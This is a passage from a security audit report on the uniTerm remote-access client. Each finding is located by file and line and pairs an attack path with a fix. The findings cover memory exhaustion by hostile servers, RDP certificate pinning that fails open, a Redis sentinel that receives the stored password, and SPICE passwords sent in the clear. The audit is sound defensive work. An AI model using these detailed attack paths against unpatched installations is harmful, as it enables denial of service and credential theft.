- **成立条件（conditional）**：The ssh library used here (Session.Output) buffers the whole remote stream without a size cap and does not itself bound the wait, and the forked x/crypto module recorded at docs/dev/2026-10-18-security-audit-findings.md:643 adds no such cap.
- **攻击者**：P1, the monitored remote host the operator opened a monitor session to; it controls every byte returned for each SSH command
- **到达路径**：pollLoop (backend/session/monitor_session.go:423-461) fires every performancePollSec=3 s (:25) -> collectPerformance() builds the script and calls session.Output(monitorRemoteCmd(...)) (:651), which buffers the entire stream of the reply -> the same uncapped pattern is used by collectSystemInfo (:357), GetProcessDetail (:1179), GetPorts (:1402), GetDisks (:1596), GetNetworkCards (:1901), GetServiceLogs (:2706), GetServices (:2732), GetServiceDetail (:2763), GetDevices (:2826), GetHardwareFru (:2871), GetHardwareLan (:2897), GetHardwareSensors (:2924) -> inferred step outside this repository: golang.org/x/crypto/ssh Session.Output accumulates all stdout into a buffer, so the remote decides how much memory the local backend allocates and when the call returns
- **缺失的控制**：No byte limit and no local deadline on the read of the remote reply. The only limit is the remote-side `timeout N sh -c` (:477-479) and the remote-side `head`/`cut` in monitorProcessScript (:970), both enforced by the untrusted host. The sibling path has the control: collectProcesses goes through readSessionOutput (:980-999) with monitorProcessOutputLimit (:1003) at :1021.
- **影响**：A hostile or compromised host can make the operator's backend allocate an arbitrary amount of memory on each automatic tick (and on every probe the UI issues) and can withhold EOF so the call and the poll loop never return; the single local process that holds the credential vault, live terminals and all sessions (A8) is exhausted or wedged, and the parsed payload is also forwarded to the renderer through emitData (:833, :1098).
- **前置条件**：The operator has an open monitor session to a hostile or compromised host; Session.Output in the forked x/crypto module must buffer without a cap (the deciding fact named in holds_if is outside this repository).
- **影响面**：other-users
- **修复方向**：Send every monitor command through readSessionOutput (or an equivalent capped reader) with a per-call cap such as monitorProcessOutputLimit, and give the read a local deadline (a timer that closes the session) so the poll loop and the binding call fail on their own; keep the remote `timeout` only as defence in depth.
- **核查理由**：collectPerformance and the other probes call session.Output(monitorRemoteCmd(...)) with only a remote-enforced timeout, while the sibling collectProcesses already uses readSessionOutput with monitorProcessOutputLimit (2 MiB), so the local backstop the file has is simply not applied on these paths.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-f108edcf34"></a>
#### F-f108edcf34 screenLineTracker keeps the current terminal line with no size cap, so remote output grows it without bound

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-memory` · **来源步骤**：unit review
- **位置**：`backend/session/password_prompt.go:273`
- **二次核查**：已确认 · 证据 backend/session/password_prompt.go:273-281
- **攻击者**：P1: the remote SSH host (hostile or compromised), which controls every byte of terminal output the session emits
- **到达路径**：remote output -> backend/session/ssh_password_prompt.go:50 w.Feed -> backend/session/password_prompt.go:415 w.tracker.Feed -> backend/session/password_prompt.go:277 put() appends to t.line for every printable rune, with no cap and no newline required
- **缺失的控制**：No maximum on the retained current-line buffer of screenLineTracker; the sibling buffers in the same package are all capped (tail at passwordPromptTailLimit, password_prompt.go:325; post-login output at postLoginExpectBufferLimit, post_login_expect.go:56; CSI parameters at maxCSIParam, output_log.go:350).
- **影响**：A remote that streams printable bytes without ever sending a newline grows the backend's memory until the local process is killed, ending every live session (A8). The watcher is built for every SSH shell session (ssh_session.go:576), so no setting has to be on.
- **前置条件**：the operator connects a normal SSH shell to the hostile or compromised host; no setting and no further user action
- **影响面**：own
- **修复方向**：Cap t.line in put() (for example stop appending and pin col once len(t.line) reaches a few thousand columns, or drop the whole line when it exceeds the cap), as writeTail already does for the tail.
- **核查理由**：put() appends to t.line with no maximum while the sibling buffers in the same package are all capped; the buffer is fed for every SSH shell session from remote-controlled bytes.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-2d45d2cdf7"></a>
#### F-2d45d2cdf7 RDP certificate pinning degrades to accept-anything when the pin file cannot be read or the new pin cannot be written

- **等级**：中（`medium`） · **置信**：medium · **类别**：`fail-open-on-error` · **来源步骤**：unit review
- **位置**：`backend/session/rdp_pins.go:119`
- **二次核查**：已确认 · 证据 backend/session/rdp_pins.go:119
- **攻击者**：P1 / a network attacker between uniTerm and the RDP host, who presents their own certificate once the pin store is unreadable or unwritable
- **到达路径**：RDP proxy terminates TLS and passes plaintext to the client (rdp_pins.go:18-24) -> checkRDPCertPin -> backend/session/rdp_pins.go:95 (pin path unresolvable), backend/session/rdp_pins.go:119 (read error other than not-exist) and backend/session/rdp_pins.go:137 (pin cannot be persisted) each log and return nil -> the connection continues with the presented certificate
- **缺失的控制**：The store is treated as absent when it exists but cannot be read, and an unpersistable pin is accepted, so a changed server identity is accepted silently; the sibling SSH check refuses in both cases (backend/session/hostkey.go:151 and backend/session/hostkey.go:176-184, 'a corrupt known_hosts must never degrade to accept-anything').
- **影响**：An active attacker reads the whole RDP session, including credentials typed into it (A4, A1), exactly the outcome the pin exists to prevent; the precondition that the file is unreadable or unwritable is environmental, which is the one inferred step.
- **前置条件**：The pin file must be unreadable or unwritable at the moment of connection (bug: it is an environmental fault, so this holds_if the deployed rdp_certs.json is unreadable/unwritable), and an active attacker must be on the path.
- **影响面**：own
- **修复方向**：Return an error instead of nil in the three branches, as the corrupt-file branch at rdp_pins.go:111 already does, so an unavailable pin store refuses the connection.
- **核查理由**：The read-error branch (rdp_pins.go:119) and the write-error branch (:137) return nil, while the corrupt-file branch at :111 fails closed and the SSH sibling verifyHostKey refuses on both error classes; the control is missing only on this path, and the deciding fact is a broken pin store outside the repository.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-bca904fb9b"></a>
#### F-bca904fb9b Redis sentinel mode dials the master address the sentinel names and sends the operator's Redis password to it

- **等级**：中（`medium`） · **置信**：high · **类别**：`ssrf-credential-leak` · **来源步骤**：unit review
- **位置**：`backend/session/redis_session.go:234`
- **二次核查**：已确认 · 证据 backend/session/redis_session.go:230-234
- **攻击者**：P1: a malicious or compromised Redis sentinel that the operator configured, which controls the reply to SENTINEL get-master-addr-by-name
- **到达路径**：redis_session.go:230 sntnl.MasterAddr() returns the sentinel-supplied host:port -> redis_session.go:234 dialWithDB("tcp", masterAddr, config.Proxy, config.User, config.Password, db) -> redis_session.go:82-93 redigoDialOptions adds redis.DialUsername/DialPassword -> redigo sends AUTH with the stored credential to that address
- **缺失的控制**：The resolved master address is never checked against the addresses the operator configured; the standalone sibling at redis_session.go:191-197 dials only the operator's own host:port.
- **影响**：The stored Redis password (asset A1) is delivered to any host and port the sentinel names, and the backend opens connections from the operator's machine to arbitrary internal or external endpoints.
- **前置条件**：the connection uses Sentinel mode and the sentinel named in the configuration is hostile or compromised
- **影响面**：own
- **修复方向**：In sentinelPool, accept the resolved master address only when its host is one of the configured sentinel hosts or an operator-supplied allow-list entry, and return an error otherwise.
- **核查理由**：The sentinel-supplied master address is never checked against any address the operator configured before the stored Redis password is sent to it over AUTH.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-aab692465e"></a>
#### F-aab692465e parseScanReply panics on a SCAN reply whose second element is not an array

- **等级**：中（`medium`） · **置信**：medium · **类别**：`denial-of-service` · **来源步骤**：unit review
- **位置**：`backend/session/redis_session.go:424`
- **二次核查**：已确认 · 证据 backend/session/redis_session.go:424
- **攻击者**：P1: a malicious or compromised Redis server, which controls the reply type of every command
- **到达路径**：server reply to SCAN -> redis_session.go:441 s.do(..., "SCAN", ...) -> redis_session.go:445 parseScanReply(reply) -> redis_session.go:424 len(pair[1].([]interface{})) is an unchecked type assertion on the server-supplied element -> panic in the goroutine serving RedisScanKeys (app_database.go:568); the crash scope depends on the binding dispatcher not recovering, which I did not read
- **缺失的控制**：The element type from the peer must be checked before use, as the sibling parseCursorBatch does with the comma-ok form at redis_session.go:780-783.
- **影响**：A hostile Redis server that answers SCAN with a non-array second element (or a two-element array of other types) kills the call and, if the caller does not recover, the whole backend process with every open session.
- **前置条件**：The operator must have a Redis session against that server and load a key page; the attacker only has to answer one command.
- **影响面**：own
- **修复方向**：Use the comma-ok form at line 424 (items, ok := pair[1].([]interface{}); if !ok { return error }) exactly as parseCursorBatch does.
- **核查理由**：Line 424 evaluates len(pair[1].([]interface{})) with an unchecked type assertion on a peer-supplied value while the cursor one line above and parseCursorBatch:780 use comma-ok; the panic is unrecovered in this repository (main.go's recover covers only the main goroutine), and only a recover inside the Wails dispatcher would contain it.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-c0149ad603"></a>
#### F-c0149ad603 S3 GetContent reads the whole object into memory with no size limit and no timeout

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/s3_session.go:648`
- **二次核查**：已确认 · 证据 backend/session/s3_session.go:648
- **攻击者**：P1, the S3-compatible endpoint; it controls the object body and how long it streams it
- **到达路径**：App.SftpGetContent / App.SftpOpenExternalEditor / App.SftpOpenWithSystem (app_file_transfer.go:516, 729, 777) -> S3Session.GetContent (backend/session/s3_session.go:632) -> FileDownload (backend/session/s3_session.go:640) -> io.ReadAll (backend/session/s3_session.go:648)
- **缺失的控制**：No cap on the bytes buffered and no deadline on the read; the local-file equivalent is stat-checked before allocation (app_terminal.go ReadFileBase64)
- **影响**：A hostile endpoint decides how much memory the backend allocates for one preview or editor open; the binding then base64-encodes the result, and the backend process can be driven to exhaustion (A8)
- **前置条件**：the operator opens (previews, edits or open-withs) a file on the hostile S3 endpoint
- **影响面**：own
- **修复方向**：Read through io.LimitReader with a fixed maximum (or check ContentLength through FileDetails first) and return an error above it, and give the request a context deadline
- **核查理由**：The binding path App.SftpGetContent/SftpOpenExternalEditor/SftpOpenWithSystem reaches io.ReadAll with no cap and no deadline, while the equivalent local readers are explicitly sized-capped.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-a5d771a93b"></a>
#### F-a5d771a93b S3 listing accumulates every page of a hostile endpoint with no cap on keys or pages

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/s3_session.go:913`
- **二次核查**：已确认 · 证据 backend/session/s3_session.go:913-936
- **攻击者**：P1, the S3-compatible endpoint the operator connected to; it controls every ListObjects response, including IsTruncated, NextContinuationToken and the key set
- **到达路径**：renderer opens a folder or starts a recursive download -> S3Session.ListRemote (backend/session/s3_session.go:234) or downloadDir (backend/session/s3_session.go:1078) -> listAllPaged (backend/session/s3_session.go:913) -> the loop at backend/session/s3_session.go:917-936 appends every page into objects/prefixes and only stops when the server says the listing is not truncated
- **缺失的控制**：No bound on the number of pages or accumulated keys, and no bound on the number of items kept in memory, before the listing is materialised
- **影响**：An endpoint that keeps answering IsTruncated with a fresh token makes the local backend grow its heap without limit on a single directory listing, until the process dies and every open session is lost (A8)
- **前置条件**：the operator lists a folder or starts a recursive download on the hostile endpoint
- **影响面**：own
- **修复方向**：Stop the loop in listAllPaged after a fixed budget (for example 10 000 keys or 20 pages) and return an error or an explicit truncated flag instead of continuing
- **核查理由**：The pagination loop stops only on a server-chosen flag and accumulates every page into memory, with no cap on pages or items.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-7d3ffd8605"></a>
#### F-7d3ffd8605 SCP recursive download size scan recurses on server-supplied names with no depth limit and no name check

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-recursion` · **来源步骤**：unit review
- **位置**：`backend/session/scp_session.go:1203`
- **二次核查**：已确认 · 证据 backend/session/scp_session.go:1194-1214
- **攻击者**：P1, the SSH host; it controls every line of the `ls -la` output that the client parses
- **到达路径**：App.SftpGet with recursive=true (app_file_transfer.go:418) -> SCPSession.Get (backend/session/scp_session.go:1248) -> startSCPTree (backend/session/scp_session.go:1311) -> dirStatsRemote (backend/session/scp_session.go:1194) -> parses the listing (backend/session/scp_session.go:1201) and recurses into path.Join(dir, e.Name) (backend/session/scp_session.go:1203)
- **缺失的控制**：No depth or entry-count limit, and no single-component check on the listing name: parseLsLine only rejects "." and ".." (backend/session/scp_session.go:346), so a name such as "x/.." makes path.Join return the same directory, whereas the transfer walker does check names (backend/session/scp_session.go:884, 926)
- **影响**：A hostile host answers each `ls -la` with a directory entry whose name folds back onto its parent, so the client recurses forever, one SSH exec channel and one retained listing per level, until the goroutine stack or the heap is exhausted and the whole backend process dies (A8)
- **前置条件**：the operator starts a recursive SCP download from the hostile host and the host answers each ls -la quickly with a self-referential directory entry
- **影响面**：own
- **修复方向**：Refuse names that are not a single component (utils.SafeRemoteName) before joining, and cap the recursion depth and the number of entries visited
- **核查理由**：The recursion walks server-supplied names with neither a depth/entry limit nor the component check that the sibling transfer walker applies, and startSCPTree runs it on the caller's goroutine.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-8ef71d8ecf"></a>
#### F-8ef71d8ecf SCP content read buffers the server-declared size and keeps reading after the caller times out

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/scp_session.go:1494`
- **二次核查**：已确认 · 证据 backend/session/scp_session.go:1494-1521
- **攻击者**：P1, the SSH host; it writes the scp source directives, including the size field of the C directive, and the bytes that follow
- **到达路径**：App.SftpGetContent / App.SftpOpenExternalEditor (app_file_transfer.go:516, 729) -> SCPSession.GetContent (backend/session/scp_session.go:1494) -> goroutine at backend/session/scp_session.go:1507 -> scpFetchFile -> receiveFileBody reads exactly the declared size (backend/session/scp_session.go:783, 798-824) into a bytes.Buffer; the 25 s timeout at backend/session/scp_session.go:1518 only returns to the caller and never stops that goroutine
- **缺失的控制**：No cap on the declared size or on the buffered bytes, and no cancellation of the fetch when the caller gives up; the same pattern buffers all of a command's stdout in runCommand (backend/session/scp_session.go:231)
- **影响**：A host that declares a very large size and keeps streaming makes the backend allocate without bound, and it keeps allocating after GetContent has already returned an error, so the process can be driven to exhaustion (A8)
- **前置条件**：the operator opens (previews or edits) a file on the hostile host over SCP
- **影响面**：own
- **修复方向**：Give scpFetchFile a context, close the exec session when the deadline passes, and refuse or limit a declared size above a fixed maximum (io.LimitReader on the body)
- **核查理由**：There is no cap on the server-declared size and no cancellation of the fetch when the caller times out, so the read outlives the request that triggered it.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-54c69dcdb6"></a>
#### F-54c69dcdb6 SFTP exec fallback skips login noise with an unbounded, deadline-free read

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/sftp_session.go:270`
- **二次核查**：已确认 · 证据 backend/session/sftp_session.go:268-278
- **攻击者**：P1, the remote SSH endpoint, which decides both whether the subsystem handshake fails with a stream-pollution error and what it writes on the exec channel afterwards
- **到达路径**：connectClient falls back when sftp.NewClient fails (backend/session/sftp_session.go:136-140) -> trySFTPExecFallback, entered only when isSFTPStreamPolluted(err) matches (backend/session/sftp_session.go:230-233) -> sess.Start(buildSFTPExecCommand()) (backend/session/sftp_session.go:248) -> skipToMarker loops on bufio.Reader.ReadString('\n') until the marker appears (backend/session/sftp_session.go:254, :268-278)
- **缺失的控制**：No byte cap on the skipped noise, no per-read deadline and no overall timeout on the fallback; ReadString accumulates one line, so a server that never sends a newline grows the buffer without bound
- **影响**：A hostile server makes the subsystem handshake fail with a pollution error and then streams data on the exec channel without the marker: Connect never returns (it runs on the caller's goroutine) and the local backend's memory grows until the process is killed (A8, W6)
- **前置条件**：the operator opens an SFTP session to the hostile host and that host fails the subsystem handshake with a message matching isSFTPStreamPolluted (which it fully controls)
- **影响面**：own
- **修复方向**：Bound the skip: wrap the reader in io.LimitReader with a small cap (e.g. 64 KiB) and return the existing marker error when it is exceeded, and run the fallback under an overall deadline so Connect always returns
- **核查理由**：The marker-skip loop has no byte bound and no timeout on the caller's goroutine, and the condition that enters it is chosen by the same hostile endpoint.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-b06b727edc"></a>
#### F-b06b727edc SFTP connect reads remote /etc/passwd and /etc/group with no size bound

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/sftp_session.go:537`
- **二次核查**：已确认 · 证据 backend/session/sftp_session.go:531-542
- **攻击者**：P1, the remote SSH/SFTP endpoint the operator dials (malicious or compromised), which controls every byte returned for /etc/passwd and /etc/group
- **到达路径**：SFTPSession.connectClient calls s.loadUserGroupMaps() on every successful connect (backend/session/sftp_session.go:163) -> loadUserGroupMaps opens the two remote files (backend/session/sftp_session.go:513-527) -> readRemoteText does io.ReadAll(f) with no Stat check and no LimitReader (backend/session/sftp_session.go:531-542) -> parseLinuxNameMap then splits the whole buffer and fills two maps (backend/session/sftp_session.go:546-560)
- **缺失的控制**：No size cap on the remote read before allocation, and no deadline on the read; the whole file is buffered and then duplicated into maps
- **影响**：A hostile server can answer the automatic connect-time read with an arbitrarily large (or endless) stream, so the single local backend process that holds every credential and live session grows without bound and is killed by the OS (asset A8, W6). No operator action beyond opening the connection is needed
- **前置条件**：the operator connects an SFTP session (or any file-panel session backed by SFTP) to the hostile endpoint
- **影响面**：own
- **修复方向**：Read through io.LimitReader(f, 1<<20) (or Stat and refuse anything larger) in readRemoteText and return nil beyond the cap, so an oversized or lying remote file degrades to numeric ids
- **核查理由**：The connect-time read of remote files that the server controls is fully buffered with no size cap and no deadline, unlike the local editor reader that caps at maxEditorFileBytes.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-05b7a43870"></a>
#### F-05b7a43870 SFTP GetContent buffers a whole remote file in memory with no cap, unlike its local and WSL siblings

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/sftp_session.go:1023`
- **二次核查**：已确认 · 证据 backend/session/sftp_session.go:1023
- **攻击者**：P1, the remote SFTP server, which chooses the size and content of any file the operator opens; also P2, the sync remote, whose blobs are fetched through the same method (backend/sync/sftp.go:97)
- **到达路径**：renderer calls SftpGetContent / the external-editor and open-with bindings (app_file_transfer.go:511, :729, :777) -> SFTPSession.GetContent starts a goroutine and waits 25 s (backend/session/sftp_session.go:992-1008) -> getContentUnlocked opens the remote path and does io.ReadAll(f) with no size check (backend/session/sftp_session.go:1010-1024) -> the bytes are base64-encoded and sent to the renderer (app_file_transfer.go:520)
- **缺失的控制**：No size bound before allocation and no cancellation of the reader when the 25 s timeout fires; the sibling readers LocalFileSession.GetContent and WSLFileSession.GetContent both go through readFileCapped(..., maxEditorFileBytes) (backend/session/local_file_session.go:306, backend/session/wsl_file_session.go:610-612) while the SFTP path, where the size is least trustworthy, has none
- **影响**：A hostile server can serve a multi-GB file (or an endless stream) for a file the operator merely clicks, or a sync pull of a hostile blob, so the local backend holds raw bytes plus base64 plus the JSON copy and is OOM-killed (A8, W6). After the 25 s timeout the goroutine keeps reading and allocating while the caller already returned
- **前置条件**：the operator opens (previews, edits or open-withs) a file on the hostile SFTP server, or sync pulls a hostile blob
- **影响面**：own
- **修复方向**：In getContentUnlocked, Stat the remote file and refuse anything above maxEditorFileBytes, then read through io.LimitReader(limit+1) because a hostile server can understate the size; on timeout close the remote file so the reader stops
- **核查理由**：The SFTP content path has neither a size bound before allocation nor cancellation on timeout, while the sibling local and WSL readers are capped; the package comment (local_file_session.go:354-358) records the remote exposure as unclosed.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-b718622fa8"></a>
#### F-b718622fa8 sshRunCommand buffers remote stdout and stderr without a cap and keeps reading after the timeout

- **等级**：中（`medium`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/shell_integration.go:439`
- **二次核查**：已确认 · 证据 backend/session/shell_integration.go:431-441, :452-457
- **攻击者**：P1, the remote SSH endpoint, which controls everything written on the exec channel opened by a tmux sidebar call
- **到达路径**：App.TmuxListSessions and the other tmux bindings call RunOneShotCommand (app_terminal.go:2076, :2094, :2108, :2121, :2132, :2156) -> SSHSession.RunOneShotCommand (backend/session/tmux_ops.go:322) -> sshRunCommand attaches an unbounded bytes.Buffer to stderr and runs sess.Output(cmd) in a goroutine (backend/session/shell_integration.go:431-441) -> on timeout it returns while closing the session asynchronously (backend/session/shell_integration.go:452-458)
- **缺失的控制**：No size cap on captured stdout or stderr, and the reader goroutine is not stopped when the timeout fires; the code comments acknowledge that Close can block on a wedged transport
- **影响**：A hostile server that streams data on the exec channel makes the backend accumulate output for the whole timeout window, and beyond it when the session close does not take effect, growing the memory of the process that holds every session (A8, W6). Inferred step: that the server can keep sending after the client closes the channel
- **前置条件**：The operator connects to the malicious/compromised host and the app issues a tmux one-shot command (TmuxListSessions and the other tmux bindings) against that session.
- **影响面**：own
- **修复方向**：Cap both captures (io.LimitReader or a bounded writer that fails past a few MiB) and, on timeout, close the session synchronously enough to stop the reader or discard the buffers, so a timed-out call retains nothing
- **核查理由**：Neither buffer has a cap and the goroutine keeps reading after the timeout returns, which the code's own comment at :452-455 acknowledges; a fast link makes gigabytes fit in the 15 s window, stopping the single backend process that holds every session (A8/W6).
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-d16d79b237"></a>
#### F-d16d79b237 SMB GetContent reads the whole remote file into memory with no size limit

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-memory-allocation` · **来源步骤**：unit review
- **位置**：`backend/session/smb_session.go:310`
- **二次核查**：已确认 · 证据 backend/session/smb_session.go:304-311 (io.ReadAll at :310); backend/session/smb_session.go:610; app_file_transfer.go:516
- **攻击者**：P1, a malicious or compromised SMB file server; it controls the byte stream returned for any file the client opens, independently of the size it reported in the listing
- **到达路径**：renderer or MCP client asks for a file's content (app_file_transfer.go:516 SftpGetContent, which applies no size check) -> SMBSession.GetContent (smb_session.go:619) -> readRemoteFile (smb_session.go:304) -> io.ReadAll(f) at smb_session.go:310 with no Stat and no LimitReader -> the whole server stream is buffered, then base64-encoded again at app_file_transfer.go:520
- **缺失的控制**：No size cap on a remote read: neither a Stat before the read nor an io.LimitReader during it, so the amount of memory is chosen by the remote endpoint
- **影响**：A server that streams endless bytes for one file the operator opens for viewing or editing exhausts the backend's memory and crashes the process (A8), dropping every other session.
- **前置条件**：The operator has an SMB session to the hostile server and opens one file for viewing/editing; no size, Stat or LimitReader guard is on the path.
- **影响面**：own
- **修复方向**：Wrap the read in io.LimitReader with the same cap the renderer uses for local files (app_terminal.go ReadFileBase64) and return an error when the file exceeds it, or Stat first and refuse files above the cap.
- **核查理由**：readRemoteFile really is an unbounded io.ReadAll over a remote stream, GetContent and its callers (app_file_transfer.go:511-521, :728-733, :775-779) apply no stat or cap, and no middleware in the fileTransferSession contract bounds it (the SFTP sibling at least has a 25s timeout).
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-f7e3aaf050"></a>
#### X-f7e3aaf050 SPICE session sends the stored password over a channel with no authentication or TLS requirement

- **等级**：中（`medium`） · **置信**：medium · **类别**：`unverified-peer-credential-disclosure` · **来源步骤**：cross-unit pass
- **位置**：`backend/session/spice_session.go:45`
- **二次核查**：已确认 · 证据 backend/session/spice_session.go:24-58 with frontend/src/vendor/spice-html5.js:5055 (and the password handoff at frontend/src/components/SPICETabContent.vue:178-191,295-297)
- **攻击者**：An on-path network attacker between the app and the SPICE host, or a compromised SPICE host, which chooses the ticket public key the renderer encrypts to
- **到达路径**：the saved SPICE password is handed to the renderer's SPICE tab (frontend/src/components/SPICETabContent.vue:297) -> SpiceMainConn({password}) connects through the local WebSocket -> SPICESession.Connect builds a plain TCP proxy to host:port with no TLS or pinning option (spice_session.go:38-45) -> the ticket is wrapped to whatever public key the peer presents (vendor/spice-html5.js ticket path; inferred step, read only at the constant level) -> an on-path attacker presents its own key and recovers the password
- **缺失的控制**：A requirement that the SPICE channel be TLS (secure port) or that the server identity be verified before a stored ticket is sent; SPICESession.Connect has no TLS or host-key parameter at all
- **影响**：The operator's stored SPICE/hypervisor password (A1) is recoverable by an attacker on the network path and can be reused against the hypervisor, and the same session is exposed to full takeover
- **前置条件**：The operator has a saved SPICE password and connects across a path the attacker can intercept (or to a compromised SPICE host); SPICE has no TLS/pinning option to satisfy instead.
- **影响面**：other-users
- **修复方向**：Require the SPICE secure channel for a non-loopback host the way validateWebDAVServerURL does for WebDAV, or refuse to send a saved password when no TLS channel was negotiated
- **核查理由**：SPICESession.Connect only starts a plain TCP relay to host:port with no TLS or host-identity parameter, and the vendored client encrypts the password with the public key taken from the link reply over that same unauthenticated channel, so whoever answers the connection decides the key; unlike SSH (hostkey.go) and RDP (rdp_pins.go) there is no identity check anywhere on this path.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-2aafffa301"></a>
#### X-2aafffa301 Local SSH tunnel binds a non-loopback ListenHost with no exposure check, publishing the forwarded target to the LAN

- **等级**：中（`medium`） · **置信**：medium · **类别**：`network-exposure` · **来源步骤**：cross-unit pass
- **位置**：`backend/session/tunnel_forward.go:265`
- **二次核查**：已确认 · 证据 backend/session/tunnel_forward.go:265-281 and :868 (validateSOCKSExposure skip), backend/store/tunnel_store.go:132-140, app.go:2319-2332
- **攻击者**：P2, the hostile or compromised sync backend that supplies tunnels.json (the LAN peer of P5 then consumes the listener)
- **到达路径**：sync blob -> TunnelStore.ImportPlain writes tunnels.json without inspecting ListenHost (backend/store/tunnel_store.go:132) -> app start runs autoStartTunnels (app.go:695) -> startTunnel honours AutoStart (app.go:2220) -> StartTunnel validates only dynamic SOCKS exposure (tunnel_forward.go:47, whose check returns nil for TunnelLocal at :868) -> startListener binds t.ListenHost verbatim (tunnel_forward.go:265-278) -> any LAN host reaches TargetHost:TargetPort through the operator's exit SSH connection
- **缺失的控制**：An exposure check for local (non-SOCKS) forwards equivalent to validateSOCKSExposure, and validation of ListenHost when a tunnel arrives from sync; a local forward cannot authenticate its clients, so a non-loopback bind needs an explicit operator decision
- **影响**：A party that controls the synced configuration gets a LAN-reachable listener on the operator's machine that forwards into the operator's internal network through the exit host, turning the operator's host into a pivot for P5 peers
- **前置条件**：Sync is configured (tunnels.json is in defaultSyncedFiles and ImportPlain writes it unchecked), P2 can write the sync remote, a saved SSH connection exists that can act as the exit, and the app is (re)started so autoStartTunnels runs; the stored SSH credential must be resolvable (keychain auto-unlock).
- **影响面**：other-users
- **修复方向**：Extend validateSOCKSExposure to TunnelLocal (refuse or require an explicit per-tunnel acknowledgement for a non-loopback ListenHost) and reject such a value when the tunnel is imported from sync
- **核查理由**：Nothing validates ListenHost on the sync import path or at start: ImportPlain unmarshals and Saves the blob verbatim, autoStartTunnels starts every AutoStart tunnel, and validateSOCKSExposure returns nil for every non-dynamic mode, so startListener binds t.ListenHost verbatim (0.0.0.0 included) and forwards to the target with no client authentication.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-de364745e1"></a>
#### F-de364745e1 WebDAV GetContent buffers the whole remote response with no size cap

- **等级**：中（`medium`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/webdav_session.go:367`
- **二次核查**：已确认 · 证据 backend/session/webdav_session.go:367
- **攻击者**：P1, a malicious or compromised WebDAV server; it controls the body of the GET response for any path the operator opens.
- **到达路径**：operator previews a remote file or opens it in the external editor -> app_file_transfer.go:516 (and :729, :777) fs.GetContent(remotePath) -> backend/session/webdav_session.go:358 GetContent -> :367 client.Read(p), which buffers the entire response body (gowebdav module, not read here — inferred step) -> app_file_transfer.go:521 base64-encodes it into a second copy for the renderer
- **缺失的控制**：No bound on the number of bytes read from the server: the transport built at webdav_session.go:79-84 sets only ResponseHeaderTimeout (no body limit), and no Stat/LimitReader check precedes the read, while the sibling file sessions cap at maxEditorFileBytes (backend/session/wsl_file_session.go:610 and :612, backend/session/local_file_session.go:306).
- **影响**：A8: one operator click on a hostile server makes the single local backend allocate an unbounded amount of memory (twice, with the base64 copy) and hold the calling goroutine for as long as the server keeps sending, crashing the process and every live session with it.
- **前置条件**：The operator must open a remote file for preview or in the external editor against that hostile server, and the server must send an arbitrarily large body.
- **影响面**：own
- **修复方向**：In WebDAVSession.GetContent, Stat the remote path and refuse anything above maxEditorFileBytes, then read through ReadStream wrapped in an io.LimitReader of limit+1 so the cap holds when the server lies about the size.
- **核查理由**：webdav_session.go:367 returns client.Read(p) unbounded and app_file_transfer.go:516/729/777 base64 the full result; the only size cap in the tree covers local/WSL sessions, and its comment acknowledges remote sessions have the same exposure without fixing it. The missing bound (no Stat guard, no LimitReader) is in this repository, so the outcome does not depend on the dependency's internals.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-fbd3d8b955"></a>
#### F-fbd3d8b955 Container file content is read into memory with no size limit

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/session/container_file_session.go:739`
- **二次核查**：已确认 · 证据 backend/session/container_file_session.go:739
- **攻击者**：P1 — a hostile or compromised container whose file the operator (or an agent tool) opens in the viewer or external editor
- **到达路径**：SftpGetContent (app_file_transfer.go:511) -> ContainerFileSession.GetContent (container_file_session.go:358) -> backend.CpRaw tar stream (container_file_session.go:366) -> readTarSingleFile -> io.ReadAll(tr) (container_file_session.go:739); the fallback path does io.ReadAll(rs) on the host temp stream (container_file_session.go:423)
